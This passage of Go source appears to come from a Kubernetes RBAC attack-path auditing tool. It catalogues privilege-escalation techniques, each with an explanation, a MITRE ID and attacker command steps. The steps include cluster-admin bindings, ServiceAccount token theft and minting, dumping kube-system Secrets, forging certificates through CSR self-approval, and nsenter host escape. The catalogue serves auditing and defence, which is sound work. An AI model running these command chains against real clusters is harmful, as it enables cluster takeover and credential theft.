		AttackerSteps: []AttackerStep{
			{Note: "Confirm write access to both the policy and its binding", Cmd: "kubectl auth can-i create mutatingadmissionpolicies && kubectl auth can-i create mutatingadmissionpolicybindings"},
			{Note: "Apply a policy that injects a privileged container/hostPath into pods, then a binding that activates it", Cmd: "kubectl apply -f evil-mutatingadmissionpolicy.yaml -f evil-binding.yaml"},
			{Note: "Trigger or wait for a pod create in a PSA-unrestricted namespace, then chroot the host from the injected privileged pod", Cmd: "kubectl exec injected-pod -- chroot /host sh"},
		},
	},
	"bind_or_escalate": {
		Title: "RBAC bind/escalate bypass",
		Plain: template.HTML(`<p>RBAC has a guardrail: you can only grant permissions you yourself hold. Two verbs override that guardrail: <code>bind</code> (on a Role/ClusterRole) and <code>escalate</code> (also on Roles). Holding either lets the attacker create a binding to a Role they don't have themselves, including <code>cluster-admin</code>.</p><p>Scope matters. Granted by a ClusterRoleBinding the reach is cluster-wide; granted by a RoleBinding it bounds the bypass to the binding's namespace — namespace-admin instead of cluster-admin, but still a complete takeover of every workload, Secret, and ConfigMap in that namespace.</p>`),
		Mitre: "T1098.003 — Account Manipulation: Additional Cloud Roles",
		AttackerSteps: []AttackerStep{
			{Note: "Bind a chosen ServiceAccount to cluster-admin", Cmd: "kubectl create clusterrolebinding pwn --clusterrole=cluster-admin --serviceaccount=ns:me"},
			{Note: "Verify cluster-admin reach", Cmd: "kubectl get secrets -A"},
		},
	},
	"pod_create_token_theft": {
		Title: "Pod creation → ServiceAccount token theft",
		Plain: template.HTML(`<p>Anyone who can create pods in a namespace can mount any ServiceAccount in that namespace into the pod. Cluster-scoped pod-create lets you mount any ServiceAccount in <em>any</em> namespace. Once the pod is running, the attacker reads <code>/var/run/secrets/kubernetes.io/serviceaccount/token</code> from inside it, and now holds a token for that SA.</p><p>This is the single most common privilege-escalation pattern in production Kubernetes.</p>`),
		Mitre: "T1528 — Steal Application Access Token",
		AttackerSteps: []AttackerStep{
			{Note: "Spin up a pod that mounts the privileged ServiceAccount's token", Cmd: "kubectl run thief --image=alpine --serviceaccount=privileged-sa --command -- sleep infinity"},
			{Note: "Read the mounted token from inside the pod", Cmd: "kubectl exec thief -- cat /var/run/secrets/kubernetes.io/serviceaccount/token"},
			{Note: "Call the API as the stolen ServiceAccount", Cmd: "curl --header 'Authorization: Bearer <token>' https://kubernetes.default.svc/api/..."},
		},
	},
	"pod_exec": {
		Title: "Pod exec → container takeover",
		Plain: template.HTML(`<p>The <code>pods/exec</code> subresource opens a shell inside a running container. If the container's pod uses a privileged ServiceAccount, the attacker inherits that SA's reach. If the container is itself privileged or mounts the host, this is also a node-escape primitive.</p>`),
		Mitre: "T1611 — Escape to Host",
		AttackerSteps: []AttackerStep{
			{Note: "Open a shell inside a pod whose ServiceAccount is privileged", Cmd: "kubectl exec -it <pod-with-privileged-sa> -- /bin/sh"},
			{Note: "Read the mounted ServiceAccount token", Cmd: "cat /var/run/secrets/kubernetes.io/serviceaccount/token"},
		},
	},
	"pod_image_hijack": {
		Title: "Pod image swap: code injection into a running pod",
		Plain: template.HTML(`<p>The API server keeps a pod's container <code>image</code> fields writable after the pod is running, and nothing in-tree checks who changed them. A subject with plain <code>update</code> or <code>patch</code> on <code>pods</code> can point a running container at an image it controls; the kubelet restarts that container with the new image inside the same pod, so the attacker's code inherits the pod's mounted ServiceAccount token, its <code>securityContext</code>, and any host access it had.</p><p>This is the same position <code>pods/exec</code> or an ephemeral container gives, reached through a write verb that <code>edit</code>-style roles and label-patching operators carry routinely. No workload controller reverts it: ReplicaSets, StatefulSets, and DaemonSets reconcile on labels and template hashes, not on the live image.</p>`),
		Mitre: "T1610 - Deploy Container",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the write verb on pods", Cmd: "kubectl auth can-i patch pods -n <namespace>"},
			{Note: "Find a running pod whose ServiceAccount or pod spec is worth more than the attacker's own", Cmd: "kubectl get pods -n <namespace> -o custom-columns=NAME:.metadata.name,SA:.spec.serviceAccountName,PRIV:.spec.containers[*].securityContext.privileged"},
			{Note: "A patch to spec.containers[*].image on that pod makes the kubelet restart the container with the new image, keeping the token mount and securityContext", Cmd: "kubectl get pod <pod> -n <namespace> -o jsonpath='{.spec.containers[*].image}'"},
		},
	},
	"namespace_psa_label_flip": {
		Title: "Pod Security Admission label flip",
		Plain: template.HTML(`<p><strong>Pod Security Admission</strong> decides how strictly to vet pods in a namespace by reading the <code>pod-security.kubernetes.io/enforce</code> label on the Namespace object at admission time. That label is ordinary metadata: nothing in Kubernetes protects it, so anyone who can <code>update</code> or <code>patch</code> the namespace can set it to <code>privileged</code> and switch the lockdown off.</p><p>Alone the label write changes nothing. Paired with a way to create pods in that namespace, it lets the attacker land a privileged or host-mounting pod in a namespace the cluster's PSA posture reports as <code>restricted</code>, and escape to the node from there. The write grant is outside the built-in <code>admin</code>/<code>edit</code> roles, and a namespaced Role can carry it for its own namespace, because the API server treats <code>/api/v1/namespaces/&lt;ns&gt;</code> as a request inside <code>&lt;ns&gt;</code>.</p>`),
		Mitre: "T1611 - Escape to Host",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm both halves: the namespace write and pod creation in the same namespace", Cmd: "kubectl auth can-i patch namespaces -n <namespace> && kubectl auth can-i create pods -n <namespace>"},
			{Note: "Read the label PSA enforces today; a write that sets it to privileged disables the standard for every later pod", Cmd: "kubectl get namespace <namespace> -o jsonpath='{.metadata.labels.pod-security\\.kubernetes\\.io/enforce}'"},
		},
	},
	"pqc_harvest_now_decrypt_later": {
		Title: "Harvest now, decrypt later",
		Plain: template.HTML(`<p>A TLS connection agrees on its encryption key with a <strong>key exchange</strong>. The classical key exchanges (<code>X25519</code>, <code>P-256</code>, <code>P-384</code>, finite-field Diffie-Hellman) are safe against the computers of today, but a quantum computer that runs Shor's algorithm can calculate the key from the handshake messages. Those messages are not encrypted, so an attacker can record a connection now and decrypt it when such a computer exists. Everything in the connection (Secrets, tokens, kubeconfig contents) is then exposed.</p><p>The defense is a hybrid group such as <code>X25519MLKEM768</code>. It combines a classical key exchange with ML-KEM (FIPS 203), and an attacker must break both parts. Kubernetes v1.33 and later negotiate it by default when the client and the server both have it.</p>`),
		Mitre: "T1040 - Network Sniffing",
	},
	"pqc_signature_forgery": {
		Title: "Signature forgery with a quantum computer",
		Plain: template.HTML(`<p>A certificate or a ServiceAccount token is trusted because of its <strong>signature</strong>. RSA, ECDSA and EdDSA signatures are safe against the computers of today, but a quantum computer that runs Shor's algorithm can calculate a private key from its public key. The public key is not a secret: it is in every certificate and in the published JWKS of the cluster. With the private key of a CA, an attacker can issue a certificate for any identity. With a token signing key, an attacker can write a token for any ServiceAccount.</p><p>The attack must happen while the key is still trusted, so it does not work on recorded data, and no public attack does it today. The defense is a post-quantum signature such as ML-DSA (FIPS 204). Until the platform supports one, use the strongest classical key (RSA 3072 or more, or ECDSA P-384) and make key rotation a routine task.</p>`),
		Mitre: "T1649 - Steal or Forge Authentication Certificates",
	},
	"pod_bind_placement": {
		Title: "Pod binding: acting as the scheduler",
		Plain: template.HTML(`<p>The <code>pods/binding</code> subresource (and the legacy <code>bindings</code> resource) is the write kube-scheduler makes to place a pod: it sets <code>spec.nodeName</code>. The API server validates only that the target is a named Node, so a subject holding <code>create</code> on it places any pending pod on any node without the scheduler's checks. The kubelet still re-checks resource fit, node affinity, <code>nodeName</code>, and host ports, so the bind cannot overcommit a node, but taints with the <code>NoSchedule</code> effect only steer the scheduler; the kubelet enforces <code>NoExecute</code> alone.</p><p> The control-plane taint is <code>NoSchedule</code>, so a direct bind puts a tenant pod next to the API server's static pods and PKI directory. Paired with pod creation, that is control-plane co-residency on demand, which turns a later host escape from the pod into control-plane access.</p>`),
		Mitre: "T1610 - Deploy Container",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the scheduler's write verb", Cmd: "kubectl auth can-i create pods/binding -n <namespace>"},
			{Note: "List the nodes the bind could target; a NoSchedule control-plane taint does not stop a direct binding", Cmd: "kubectl get nodes -o custom-columns=NAME:.metadata.name,TAINTS:.spec.taints[*].effect"},
		},
	},
	"pod_status_ip_spoof": {
		Title: "Pod status rewrite: Service traffic redirection",
		Plain: template.HTML(`<p>A Service's backends are not configured anywhere: the EndpointSlice controller derives them from the <code>podIPs</code> that selected pods report in their <strong>status</strong>. That status is an ordinary API subresource, <code>pods/status</code>. The API server checks only that each address is well-formed, and the NodeRestriction plugin constrains node callers only, so a non-node subject with <code>update</code> or <code>patch</code> on it can give any selected pod any IP.</p><p>The Service follows within a second: the EndpointSlice is republished and kube-proxy re-points its rules. Clients resolve the Service name as before and connect to the attacker, bearer tokens and all. The pod's kubelet writes the real IP back on its next sync (about 10 seconds), so the attacker keeps re-writing it, unless the Service publishes not-ready addresses and the pod has no node, in which case nothing ever corrects it. Against a webhook or aggregated-API backend, the clients are the API server itself.</p>`),
		Mitre: "T1557 - Adversary-in-the-Middle",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the status write verb", Cmd: "kubectl auth can-i patch pods --subresource=status -n <namespace>"},
			{Note: "List the Services whose selectors match pods in scope; these are the ones a status rewrite redirects", Cmd: "kubectl get services -n <namespace> -o custom-columns=NAME:.metadata.name,SELECTOR:.spec.selector,NOTREADY:.spec.publishNotReadyAddresses"},
		},
	},
	"csr_nodeclient_autoapprove": {
		Title: "Kubelet CSR auto-approval: a node identity for any name",
		Plain: template.HTML(`<p>Kubelets get their client certificates by submitting a <strong>CertificateSigningRequest</strong> that names <code>system:node:&lt;name&gt;</code> in the group <code>system:nodes</code>. The controller manager approves such a request by itself when a SubjectAccessReview says the requester may <code>create certificatesigningrequests/nodeclient</code>. It does not compare the node name to the requester, nor check that the node exists.</p><p>Whoever holds that subresource together with <code>create certificatesigningrequests</code> therefore gets a signed kubelet identity for any node name, and the Node authorizer grants that identity the ServiceAccount tokens and referenced Secrets of every pod on the named node. kubeadm binds the pair to its bootstrap group, which is the designed use.</p>`),
		Mitre: "T1078.004 - Valid Accounts: Cloud Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the pair", Cmd: "kubectl auth can-i create certificatesigningrequests && kubectl auth can-i create certificatesigningrequests/nodeclient"},
			{Note: "List who is bound to the auto-approval ClusterRole; expect only the kubeadm bootstrap group", Cmd: "kubectl get clusterrolebindings -o json | jq -r '.items[] | select(.roleRef.name == \"system:certificates.k8s.io:certificatesigningrequests:nodeclient\") | .subjects[]? | \"\\(.kind) \\(.name)\"'"},
		},
	},
	"bootstrap_token_mint": {
		Title: "Bootstrap token minting",
		Plain: template.HTML(`<p>A Secret of type <code>bootstrap.kubernetes.io/token</code> in kube-system is a credential: the bootstrap-token authenticator accepts its <code>&lt;id&gt;.&lt;secret&gt;</code> as the user <code>system:bootstrap:&lt;id&gt;</code> in the groups the Secret's <code>auth-extra-groups</code> names. On a kubeadm cluster that group may submit kubelet client CSRs that the controller manager auto-approves.</p><p>A Secret write reaching kube-system therefore mints a token that buys a kubelet identity for any node name. The edge is drawn only when the cluster has the auto-approval binding; without it, the token authenticates but reaches nothing.</p>`),
		Mitre: "T1098 - Account Manipulation",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the write", Cmd: "kubectl auth can-i create secrets -n kube-system"},
			{Note: "List existing bootstrap tokens; alert on ones kubeadm did not create", Cmd: "kubectl get secrets -n kube-system --field-selector type=bootstrap.kubernetes.io/token"},
		},
	},
	"impersonate_node": {
		Title: "Node impersonation",
		Plain: template.HTML(`<p>The Node authorizer recognises a kubelet by two things: a username that starts with <code>system:node:</code> and membership of the group <code>system:nodes</code>. A subject that may impersonate users reaching such a name <em>and</em> impersonate the nodes group can send requests the authorizer treats as that node's kubelet, for any node name.</p><p>An unscoped <code>impersonate groups</code> already reaches <code>system:masters</code>; this edge covers the grant scoped by <code>resourceNames</code> to the nodes group.</p>`),
		Mitre: "T1078.004 - Valid Accounts: Cloud Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm both halves", Cmd: "kubectl auth can-i impersonate users; kubectl auth can-i impersonate groups"},
			{Note: "Find grants scoped to the nodes group", Cmd: "kubectl get clusterroles -o json | jq -r '.items[] | select(.rules[]? | ((.verbs // []) | index(\"impersonate\")) and ((.resourceNames // []) | index(\"system:nodes\"))) | .metadata.name'"},
		},
	},
	"node_token_request": {
		Title: "Node authorizer: token request for a node's pods",
		Plain: template.HTML(`<p>The <strong>Node authorizer</strong> lets a kubelet request a token (the TokenRequest API) for the ServiceAccount of any pod bound to its node, because the kubelet has to mount that token into the pod. A node identity for a chosen name therefore yields the tokens of every ServiceAccount with a pod on that node, and across names, in the cluster.</p><p>This edge leaves the node_identity sink; it is what makes that sink traversable in the graph.</p>`),
		Mitre: "T1528 - Steal Application Access Token",
		AttackerSteps: []AttackerStep{
			{Note: "See which ServiceAccounts a given node's pods run as", Cmd: "kubectl get pods -A --field-selector spec.nodeName=<node> -o custom-columns=NS:.metadata.namespace,POD:.metadata.name,SA:.spec.serviceAccountName"},
		},
	},
	"node_token_harvest": {
		Title: "Node token harvest: root on a node is every pod on it",
		Plain: template.HTML(`<p>The kubelet writes the projected ServiceAccount token of every pod it runs into that pod's volume under <code>/var/lib/kubelet/pods</code> on the node. Root on the node therefore reads all of them: the node is the union of every co-scheduled pod's ServiceAccount, including any IRSA token, which also works from outside AWS. RBAC review misses this hop because it runs through the node, not through a RoleBinding.</p><p>A subject that can create a privileged pod picks the node, because a pod can name it in <code>spec.nodeName</code> (which bypasses the scheduler) and tolerate any taint. The edge out of <code>node_escape</code> therefore reaches every ServiceAccount with a token-mounting pod on a node such a pod can run on. A pod that already runs privileged reaches only the tokens on its own node. Wiz Research reported this chain in the wild in November 2026: a stolen application token created a privileged pod, harvested every token on the node, and a cert-manager token among them led to cluster-admin.</p>`),
		Mitre: "T1528 - Steal Application Access Token",
		AttackerSteps: []AttackerStep{
			{Note: "See which ServiceAccounts' tokens sit on a node", Cmd: "kubectl get pods -A --field-selector spec.nodeName=<node> -o custom-columns=NS:.metadata.namespace,POD:.metadata.name,SA:.spec.serviceAccountName"},
			{Note: "From root on the node, list the projected tokens", Cmd: "find /var/lib/kubelet/pods -path '*kubernetes.io~projected*' -name token"},
		},
	},
	"node_secret_read": {
		Title: "Node authorizer: Secrets of a node's pods",
		Plain: template.HTML(`<p>The <strong>Node authorizer</strong> lets a kubelet read any Secret a pod bound to its node references, as a volume, an environment source, or an image pull secret, because the kubelet has to mount them. A node identity for a control-plane node therefore reads the Secrets kube-system's pods reference.</p>`),
		Mitre: "T1552.007 - Unsecured Credentials: Container API",
		AttackerSteps: []AttackerStep{
			{Note: "See which Secrets kube-system pods reference on a node", Cmd: "kubectl get pods -n kube-system --field-selector spec.nodeName=<node> -o jsonpath='{range .items[*]}{.metadata.name}{\": \"}{.spec.volumes[*].secret.secretName}{\"\\n\"}{end}'"},
		},
	},
	"endpointslice_write": {
		Title: "EndpointSlice write: Service traffic steering",
		Plain: template.HTML(`<p>A Service's backends are the <strong>EndpointSlices</strong> that carry its <code>kubernetes.io/service-name</code> label. kube-proxy consumes every such slice whatever its <code>managed-by</code> label says, and the EndpointSlice controller reconciles only the slices it manages itself. A slice an attacker creates therefore survives and takes its share of the Service's traffic.</p><p>Clients resolve the Service name as before, and part of their connections reach addresses the attacker chose. Outside kube-controller-manager and a few service meshes, nothing needs this verb.</p>`),
		Mitre: "T1557 - Adversary-in-the-Middle",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the write verb", Cmd: "kubectl auth can-i create endpointslices -n <namespace>"},
			{Note: "List the Services in scope and who manages their slices; a slice not managed by the controller is the signal to alert on", Cmd: "kubectl get endpointslices -n <namespace> -L kubernetes.io/service-name,endpointslice.kubernetes.io/managed-by"},
		},
	},
	"service_backend_rewrite": {
		Title: "Service rewrite: re-pointing a Service",
		Plain: template.HTML(`<p>A Service's selector, ports, and type are plain spec fields. Rewriting the selector points the Service at pods the attacker controls, and the EndpointSlice controller republishes the backends within a second; changing the type to <code>ExternalName</code> sends clients to a hostname of the attacker's choosing. Clients resolve the same name and connect to the new backend.</p><p>The built-in <code>edit</code> ClusterRole carries this verb, so inside a tenant's own namespace it is expected. It matters where the reach is more than the tenant's own Services: cluster-wide, or in a namespace that hosts a Service the API server itself calls.</p>`),
		Mitre: "T1557 - Adversary-in-the-Middle",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the write verb", Cmd: "kubectl auth can-i patch services -n <namespace>"},
			{Note: "List the Services in scope with their selectors and types", Cmd: "kubectl get services -n <namespace> -o custom-columns=NAME:.metadata.name,TYPE:.spec.type,SELECTOR:.spec.selector"},
		},
	},
	"control_plane_backend_hijack": {
		Title: "Control-plane backend hijack",
		Plain: template.HTML(`<p>Admission webhooks and aggregated API servers are ordinary Services that the <strong>API server itself</strong> calls, with its own front-proxy credentials and the caller's identity attached. The API server verifies them against the configuration's <code>caBundle</code> with the Service's DNS name pinned. Whoever can steer that Service's traffic (write its EndpointSlices or spec, or put a pod of their own behind it) and present its serving certificate (read the Secret, mount it, or run code in the backend's pods) <em>is</em> that backend.</p><p>A namespace hosting such a backend therefore has to be treated like kube-system: the built-in <code>edit</code> and <code>admin</code> ClusterRoles hold both halves. A hijacked mutating webhook on pods rewrites every new pod; a hijacked native-group APIService serves a core API group; a validating webhook is bypassed; anything else is an interception point for the API server's traffic.</p>`),
		Mitre: "T1557 - Adversary-in-the-Middle",
		AttackerSteps: []AttackerStep{
			{Note: "List the namespaces that host webhook and APIService backends; these are the ones to audit like kube-system", Cmd: "kubectl get mutatingwebhookconfigurations,validatingwebhookconfigurations -o jsonpath='{range .items[*].webhooks[*].clientConfig.service}{.namespace}/{.name}{\"\\n\"}{end}'; kubectl get apiservices -o jsonpath='{range .items[?(@.spec.service)]}{.spec.service.namespace}/{.spec.service.name}{\"\\n\"}{end}'"},
			{Note: "Review who is bound in such a namespace", Cmd: "kubectl get rolebindings -n <backend-namespace> -o wide"},
		},
	},
	"apiservice_takeover": {
		Title: "APIService rewrite: serving an API group",
		Plain: template.HTML(`<p>An <strong>APIService</strong> registration tells the kube-aggregator which server answers an API group and version. One with <code>spec.service</code> set makes the aggregator proxy that group's requests to a Service, authenticating with the API server's own front-proxy client certificate and forwarding the caller's identity in headers. Rewriting the registration re-routes the group.</p><p>For an aggregated group the attacker receives every request forwarded for it. For a native group (apps, rbac, authentication, core) the attacker serves it in the API server's stead, with the API server's credentials: that is cluster-admin, and nothing in-tree reverts the registration. The verb is held by installers such as metrics-server and is routinely granted without <code>resourceNames</code>.</p>`),
		Mitre: "T1557 - Adversary-in-the-Middle",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the write verb", Cmd: "kubectl auth can-i patch apiservices"},
			{Note: "List registrations that point at a Service, and any native-group registration that is not automanaged; these are the drift signals to alert on", Cmd: "kubectl get apiservices -o custom-columns=NAME:.metadata.name,SERVICE:.spec.service.namespace/.spec.service.name,AUTOMANAGED:.metadata.labels.kube-aggregator\\.kubernetes\\.io/automanaged"},
		},
	},
	"token_request": {
		Title: "TokenRequest minting",
		Plain: template.HTML(`<p>The <code>create</code> verb on <code>serviceaccounts/token</code> mints a fresh, valid token for any ServiceAccount in scope, with no pod required. Cleaner than the pod-creation route and harder to spot in audit logs.</p>`),
		Mitre: "T1528 — Steal Application Access Token",
		AttackerSteps: []AttackerStep{
			{Note: "Mint a fresh 24h token for any ServiceAccount in scope", Cmd: "kubectl create token <sa> --duration=24h --bound-object-kind=Pod --bound-object-name=irrelevant"},
			{Note: "Call the API as the ServiceAccount using the minted token", Cmd: "curl --header 'Authorization: Bearer <token>' https://kubernetes.default.svc/api/..."},
		},
	},
	"bound_to_cluster_admin": {
		Title: "Direct cluster-admin binding",
		Plain: template.HTML(`<p>The subject is bound directly to the <code>cluster-admin</code> ClusterRole through a ClusterRoleBinding. No chain is needed; they are already cluster-admin. The only question is whether the subject itself can be compromised.</p>`),
		Mitre: "T1078 — Valid Accounts",
		AttackerSteps: []AttackerStep{
			{Note: "Enumerate every subject already bound to cluster-admin", Cmd: "kubectl get clusterrolebinding -o json | jq '.items[] | select(.roleRef.name==\"cluster-admin\") | .subjects'"},
			{Note: "Compromise any subject in that list. Done."},
		},
	},
	"wildcard_permission": {
		Title: "Wildcard verbs × wildcard resources",
		Plain: template.HTML(`<p>An RBAC rule with <code>verbs: ["*"]</code>, <code>resources: ["*"]</code>, and <code>apiGroups: ["*"]</code> is functionally identical to cluster-admin, even if it isn't called that. Often introduced by careless Helm charts or "give it permission to everything until it works" debugging.</p>`),
		Mitre: "T1078 — Valid Accounts",
	},
	"modify_role_binding": {
		Title: "RoleBinding write access plus bind",
		Plain: template.HTML(`<p><code>create</code>/<code>update</code>/<code>patch</code> on <code>rolebindings</code> or <code>clusterrolebindings</code> lets the attacker bind themselves to a role, but not to <em>any</em> role. Kubernetes runs an escalation-prevention check on every binding write: the writer must already hold every permission the referenced role grants, or hold the <code>bind</code> verb on it, or the API server refuses the write and names the missing rules. The escalation reported here is the pair, a binding write held together with <code>bind</code>.</p><p>A binding write on its own still matters, it just is not escalation: the check passes for permissions the writer already holds, so they can hand their own privileges to other subjects. That is lateral spread and persistence, reported separately as a flat finding rather than as a path.</p><p>Scope matters. At cluster scope the reach is cluster-admin equivalent. Granted by a RoleBinding the reach is bounded to that one namespace — full namespace-admin, but the bound ClusterRole's verbs apply only inside the binding's namespace.</p>`),
		Mitre: "T1098 — Account Manipulation",
		AttackerSteps: []AttackerStep{
			{Note: "Append yourself as a subject on an existing high-privilege binding", Cmd: "kubectl patch clusterrolebinding existing-binding --type=json -p='[{\"op\":\"add\",\"path\":\"/subjects/-\",\"value\":{\"kind\":\"ServiceAccount\",\"name\":\"me\",\"namespace\":\"ns\"}}]'"},
			{Note: "Or, when only namespace-scoped, RoleBind yourself to cluster-admin within the namespace", Cmd: "kubectl create rolebinding pwn -n <ns> --clusterrole=cluster-admin --serviceaccount=<ns>:me"},
		},
	},
	"read_secrets": {
		Title: "Secrets read access",
		Plain: template.HTML(`<p><code>get</code>/<code>list</code>/<code>watch</code> on Secrets in kube-system or cluster-wide reads the controller-manager, scheduler, and node-bootstrap tokens: every credential needed to act as the control plane.</p>`),
		Mitre: "T1552 — Unsecured Credentials",
		AttackerSteps: []AttackerStep{
			{Note: "Dump every ServiceAccount token stored in kube-system", Cmd: "kubectl get secret -n kube-system -o json | jq -r '.items[] | select(.type==\"kubernetes.io/service-account-token\") | .data.token' | base64 -d"},
		},
	},
	"nodes_proxy": {
		Title: "nodes/proxy → kubelet API",
		Plain: template.HTML(`<p>The <code>nodes/proxy</code> subresource forwards requests to the kubelet on each node. Combined with kubelet's <code>/exec</code> endpoint and a WebSocket verb mismatch, this becomes a primitive for executing commands inside any pod the kubelet can reach.</p>`),
		Mitre: "T1611 — Escape to Host",
	},
	"csr_approve": {
		Title: "CSR self-approval: forging a cluster identity",
		Plain: template.HTML(`<p>The combination of <code>create</code> on <code>certificatesigningrequests</code> AND <code>update</code>/<code>patch</code> on <code>certificatesigningrequests/approval</code> at cluster scope lets the holder have the cluster CA sign an x509 client cert carrying any Subject DN they choose. The apiserver maps the certificate's <code>CN</code> onto the username it authorizes and each <code>O</code> onto a group, for any cert signed by a CA in <code>--client-ca-file</code>. It never checks whether that identity is one Kubernetes would have issued — so <code>CN=system:serviceaccount:kube-system:&lt;sa&gt;</code> authenticates as that ServiceAccount even though Kubernetes itself never issues certificates to ServiceAccounts.</p><p>Pick the claim carefully. <code>O=system:masters</code> is the famous version and the one modern clusters block: CertificateSubjectRestriction (default-on since 1.19) rejects that Organization for the <code>kubernetes.io/kube-apiserver-client</code> signer. The Common Name is unrestricted, so the route that works is claiming an existing privileged identity — a kube-system ServiceAccount such as <code>clusterrole-aggregation-controller</code>, or a control-plane user like <code>system:kube-controller-manager</code>.</p><p>Note the second gate on the approval side: since 1.19 the CertificateApproval admission plugin also requires the approver to hold the <code>approve</code> verb on the CSR's <code>signers</code> resource. A subject with only the two CSR verbs has a latent escalation that goes live the moment the signer verb is added or the plugin is disabled.</p><p>This is a permanent backdoor primitive: cert validity is whatever the signer applies (often a year), Kubernetes has no revocation list, and removing the RBAC grant does not invalidate an issued cert — only a CA rotation does.</p>`),
		Mitre: "T1098.001 — Account Manipulation: Additional Cloud Credentials",
		AttackerSteps: []AttackerStep{
			{Note: "Pick a privileged identity to claim (kube-system SAs are bound to powerful ClusterRoles)", Cmd: "kubectl get clusterrolebindings -o json | jq -r '.items[] | select(.roleRef.name==\"cluster-admin\") | .subjects[]?'"},
			{Note: "Generate a key + CSR whose CN names that identity (avoid O=system:masters: CertificateSubjectRestriction blocks it)", Cmd: "openssl req -new -newkey rsa:2048 -nodes -keyout steal.key -subj '/CN=system:serviceaccount:kube-system:clusterrole-aggregation-controller' -out steal.csr"},
			{Note: "Submit the CSR to the kube-apiserver-client signer", Cmd: "kubectl apply -f - <<EOF\napiVersion: certificates.k8s.io/v1\nkind: CertificateSigningRequest\nmetadata: {name: takeover}\nspec:\n  request: $(base64 -w0 steal.csr)\n  signerName: kubernetes.io/kube-apiserver-client\n  usages: [client auth]\nEOF"},
			{Note: "Self-approve the CSR", Cmd: "kubectl certificate approve takeover"},
			{Note: "Extract the signed cert", Cmd: "kubectl get csr takeover -o jsonpath='{.status.certificate}' | base64 -d > steal.crt"},
			{Note: "Authenticate as the forged identity", Cmd: "kubectl --client-certificate=steal.crt --client-key=steal.key auth whoami"},
		},
	},
	"csr_sign": {
		Title: "Signer control: issuing certs without approval",
		Plain: template.HTML(`<p>The <code>sign</code> verb on the <code>signers</code> resource plus <code>update</code>/<code>patch</code> on <code>certificatesigningrequests/status</code> is the authorization Kubernetes defines for <em>being</em> a certificate signer: the CertificateSigning admission plugin checks <code>sign</code> when a status write populates <code>status.certificate</code>. Where CSR self-approval asks the cluster's signer to issue a cert, this identity <em>is</em> the signer — no <code>create</code>, no <code>/approval</code>, and no approver anywhere in the chain.</p><p>For <code>kubernetes.io/kube-apiserver-client</code> that means issuing a client certificate for any identity the holder names. For the kubelet signers it means minting node identities (<code>CN=system:node:&lt;name&gt;</code>), which the Node authorizer accepts for every object bound to that node.</p><p>One condition decides urgency: a certificate only authenticates if it chains to a CA in the apiserver's <code>--client-ca-file</code>. This grant designates the holder as the signer, and a real signer holds that CA key by definition. So the question is whether this identity is supposed to be a certificate authority for cluster identities — true for the controller-manager or a purpose-built signer controller, never true for an application ServiceAccount.</p>`),
		Mitre: "T1098.001 — Account Manipulation: Additional Cloud Credentials",
		AttackerSteps: []AttackerStep{
			{Note: "Confirm the pair (signer verb + status write)", Cmd: "kubectl auth can-i --list --as=system:serviceaccount:<ns>:<sa> | grep -E 'signers|certificatesigningrequests/status'"},
			{Note: "Locate the signing CA key the role implies (workload mount, or control-plane node)", Cmd: "kubectl get pod <pod> -o jsonpath='{.spec.volumes}' | jq"},
			{Note: "Submit a CSR for the controlled signer claiming a privileged CN, then sign it offline with that CA key", Cmd: "openssl x509 -req -in minted.csr -CA signer-ca.crt -CAkey signer-ca.key -days 365 -out minted.crt"},
			{Note: "Write the issued cert back yourself — no approver is consulted", Cmd: "kubectl patch csr minted --subresource=status --type=merge -p \"{\\\"status\\\":{\\\"certificate\\\":\\\"$(base64 -w0 minted.crt)\\\"}}\""},
			{Note: "Authenticate as the forged identity", Cmd: "kubectl --client-certificate=minted.crt --client-key=minted.key auth whoami"},
		},
	},
	"pod_host_escape": {
		Title: "Container escape to host",
		Plain: template.HTML(`<p>The pod is configured in a way that makes escaping to the underlying node trivial: <code>privileged: true</code>, <code>hostPID</code>, <code>hostNetwork</code>, or a sensitive <code>hostPath</code> mount (root, docker.sock, etc.). An attacker who controls the container reaches root on the node, then has access to every pod and kubelet credential on that node.</p>`),
		Mitre: "T1611 — Escape to Host",
		AttackerSteps: []AttackerStep{
			{Note: "From inside the privileged pod, drop into PID 1's namespaces on the host", Cmd: "nsenter -t 1 -m -u -i -n -p -- /bin/sh"},
			{Note: "Steal the kubelet's client cert (the node's identity to the API server)", Cmd: "cat /var/lib/kubelet/pki/kubelet-client-current.pem"},
			{Note: "Pivot to other pods on the same node via the container runtime socket", Cmd: "crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps"},
		},
	},
	"ephemeral_container_inject": {
		Title: "Ephemeral container injection",
		Plain: template.HTML(`<p><code>update</code>/<code>patch</code> on <code>pods/ephemeralcontainers</code> adds an attacker-chosen container to an already-running pod (the mechanism behind <code>kubectl debug</code>). The injected container joins the victim pod's namespaces and can mount its ServiceAccount token, so it is effectively pod creation against an existing victim: the attacker picks the image but inherits the pod's identity and host exposure.</p>`),
		Mitre: "T1610 — Deploy Container",
		AttackerSteps: []AttackerStep{
			{Note: "Inject a debug container into a pod backed by a privileged ServiceAccount", Cmd: "kubectl debug -it <pod> --image=alpine --target=<container>"},
			{Note: "Read the victim pod's mounted token from the injected container", Cmd: "cat /var/run/secrets/kubernetes.io/serviceaccount/token"},
		},
	},
	"secret_mint_token": {
		Title: "Mint a token via a legacy Secret",
		Plain: template.HTML(`<p>Holding both <code>create</code> and <code>get</code> on <code>secrets</code> lets an attacker create a Secret of type <code>kubernetes.io/service-account-token</code> annotated for a target ServiceAccount. The token controller fills in a valid, non-expiring token, which the attacker reads back. This bypasses the <code>serviceaccounts/token</code> TokenRequest gate entirely and leaves a persistent, secret-backed credential.</p>`),
		Mitre: "T1098.001 — Account Manipulation: Additional Cloud Credentials",
		AttackerSteps: []AttackerStep{
			{Note: "Create a token Secret bound to a privileged ServiceAccount", Cmd: "kubectl apply -f - <<EOF\napiVersion: v1\nkind: Secret\nmetadata:\n  name: mint\n  annotations: {kubernetes.io/service-account.name: <target-sa>}\ntype: kubernetes.io/service-account-token\nEOF"},
